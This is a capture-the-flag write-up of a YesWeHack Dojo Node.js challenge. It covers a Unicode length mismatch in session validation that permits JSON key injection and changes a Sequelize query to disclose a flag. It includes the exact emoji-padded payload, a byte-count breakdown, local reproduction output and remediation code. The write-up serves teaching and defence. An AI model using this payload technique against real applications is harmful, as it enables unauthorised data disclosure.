# Unicode Session Validation Bypass Leading to JSON Injection

**YesWeHack Dojo · Challenge write-up · JavaScript / Node.js / Sequelize**

[Back to research index](../../README.md)

| Item | Detail |
|---|---|
| Setting | YesWeHack Dojo challenge, identified by the researcher |
| Entry point | A user-controlled session value passed through `decodeURIComponent` and `parseCookie` |
| Root causes | Mismatched string and buffer lengths, JSON string interpolation, and unrestricted query-condition structure |
| Reported outcome | Disclosure of the challenge flag through selection of user record ID 1 |
| Local verification | Validation bypass, injected object, and two remediation checks reproduced in Node.js v24.15.0 |
| Verification boundary | Source-snippet reproduction; hosted challenge, complete cookie parser, and live ORM/database execution were not independently retested |

## Summary

The application validates a session string before embedding it in JSON. Validation converts the string into a UTF-8 byte buffer but uses JavaScript's UTF-16 string length as the loop bound. A prefix of multibyte characters consumes the entire validation window, leaving a suffix unchecked.

That suffix closes the intended JSON string and introduces a duplicate `session` property. Parsing produces a different object shape, which the application passes directly to Sequelize as its `where` condition. Instead of looking up a user by session value, the query selects a user by ID.

In the submitted challenge report, user ID 1 contains the flag in its session field. Selecting that record satisfies the application's disclosure condition.

## Relevant workflow

The provided source excerpts show the following lookup.

```javascript
const cookie = parseCookie(decodeURIComponent("INPUT"));

const record = await Users.findOne({
  where: cookie["session"],
});
```

The full `parseCookie` implementation is outside the supplied excerpts. The payload below uses the `id:session` format described in the submitted report.

## 1. Validation counts one representation and indexes another

```javascript
const bytes = Buffer.from(session, "utf8");

for (let i = 0; i < session.length; i++) {
  const b = bytes[i];

  const isLetter =
    (b >= 0x41 && b <= 0x5A) ||
    (b >= 0x61 && b <= 0x7A) ||
    b >= 0x80;

  if (!isLetter) {
    throw new Error("invalid game session");
  }
}
```

`session.length` counts UTF-16 code units, while `bytes[i]` indexes UTF-8 bytes. The emoji `😀` occupies two UTF-16 code units and four UTF-8 bytes. Its UTF-8 bytes also satisfy the validator's `b >= 0x80` branch.

The problem is the inconsistent indexing unit. The same loop bound cannot safely describe both representations.

## 2. A multibyte prefix keeps the suffix outside the loop

The supplied payload is shown before URL encoding.

```text
123:😀😀😀😀😀😀😀😀😀😀😀😀x"}, "session":{"id":"1
```

The session portion contains twelve emojis followed by the injection suffix.

```text
x"}, "session":{"id":"1
```

The exact lengths matter because the loop bound includes the suffix as well as the prefix.

| Component | UTF-16 code units | UTF-8 bytes |
|---|---:|---:|
| Twelve emojis | 24 | 48 |
| ASCII suffix | 23 | 23 |
| Complete session value | 47 | 71 |

The validator reads byte indexes 0 through 46. All 47 inspected bytes belong to the emoji prefix. The suffix begins at byte index 48, so none of its quotes, braces, spaces, or punctuation are checked.

This calculation explains why the payload passes even though the same ASCII suffix would fail the filter without sufficient multibyte padding.

## 3. Interpolation turns the suffix into JSON structure

The application constructs the object by interpolating the session into JSON source.

```javascript
JSON.parse(
  `{"id":${id}, "session":{"session":"${session}"}}`
);
```

With `id` equal to `123`, the injected input produces the following JSON text.

```json
{
  "id": 123,
  "session": {
    "session": "😀😀😀😀😀😀😀😀😀😀😀😀x"
  },
  "session": {
    "id": "1"
  }
}
```

For this input, JavaScript's `JSON.parse` retains the last occurrence of the duplicate `session` property. The parsed result is therefore equivalent to the following object.

```javascript
{
  id: 123,
  session: {
    id: "1"
  }
}
```

The attacker has changed the type and meaning of the nested lookup condition. No prototype manipulation is required.

## 4. The injected object changes the database condition

The application passes the entire nested object to Sequelize.

```javascript
Users.findOne({
  where: cookie["session"],
});
```

After parsing the payload, that call is equivalent to the following.

```javascript
Users.findOne({
  where: {
    id: "1",
  },
});
```

The query condition now selects a record by ID rather than by the intended session value. This is query-condition manipulation through an injected object. It does not depend on injecting raw SQL syntax.

The supplied report describes the challenge's seeded user as follows and identifies it as record ID 1.

```javascript
await Users.create({ name: "brumens", session: flag });
```

The record ID is an assumption of that challenge setup. The creation statement alone would not guarantee ID 1 in an arbitrary existing database.

## 5. The selected record satisfies the disclosure check

The challenge includes this output condition.

```javascript
if (data !== null && data?.session == flag) {
  output = flag;
}
```

The submitted report records the following result.

```text
You've Pwned It!

FLAG{N3w_L3v3l_Unl0cked}
```

This is the challenge result reported by the researcher. Preparing the write-up reproduced the parser and validation behaviour locally, without making requests to the hosted challenge.

## Local reproduction results

The vulnerable validator and JSON expression were exercised in a standalone Node.js process using the supplied session payload.

```json
{
  "prefixUtf16Units": 24,
  "prefixUtf8Bytes": 48,
  "suffixUtf16Units": 23,
  "sessionUtf16Units": 47,
  "sessionUtf8Bytes": 71,
  "originalValidatorAccepted": true,
  "resultingWhere": { "id": "1" },
  "byteLengthFixRejected": true,
  "directConstructionPreservesData": true
}
```

These checks establish that the submitted payload bypasses the shown filter and changes the parsed query object. They also establish that scanning the complete buffer rejects this payload and that direct object construction preserves the input as a string.

## Impact

The report describes an unauthenticated challenge path with no victim interaction. Exploitation bypasses session-character validation, alters the query object's structure, and selects a secret-bearing record outside the intended session lookup.

In a production application, the potential consequences would depend on the surrounding authentication, query fields, returned data, and authorisation checks. This challenge demonstrates a secret disclosure. It does not establish a vulnerability in Sequelize itself or unrestricted access to every database record.

## Remediation

### Use consistent validation units

If validation operates on UTF-8 bytes, iterate over the buffer length.

```javascript
for (let i = 0; i < bytes.length; i++) {
  const b = bytes[i];

  const allowed =
    (b >= 0x41 && b <= 0x5A) ||
    (b >= 0x61 && b <= 0x7A) ||
    b >= 0x80;

  if (!allowed) {
    throw new Error("invalid game session");
  }
}
```

This addresses the demonstrated length mismatch. The `b >= 0x80` condition still permits a broad class of non-ASCII input and does not establish that each Unicode character is a letter. Define the allowed session format explicitly and validate against that format.

### Construct objects directly

Use the session as data when building the object.

```javascript
return {
  id,
  session: {
    session,
  },
};
```

If JSON text is required for transport or storage, serialize the constructed object with `JSON.stringify`. Avoid interpolating untrusted values into JSON source.

### Fix the query shape

Validate the expected object shape and the session value's type and format. Build the database predicate from an explicit field.

```javascript
const sessionValue = cookie.session.session;

if (typeof sessionValue !== "string") {
  throw new Error("invalid session type");
}

const record = await Users.findOne({
  where: {
    session: sessionValue,
  },
});
```

This illustrates explicit field selection after structural validation. A complete implementation must also handle missing properties, reject unexpected structure according to its schema, enforce its session format, and perform the required authorisation checks.

The local checks cover the supplied payload and the demonstrated failure mode. Broader regression coverage should include ASCII inputs, multibyte prefixes, malformed cookie input, unexpected property types, and unknown query fields.
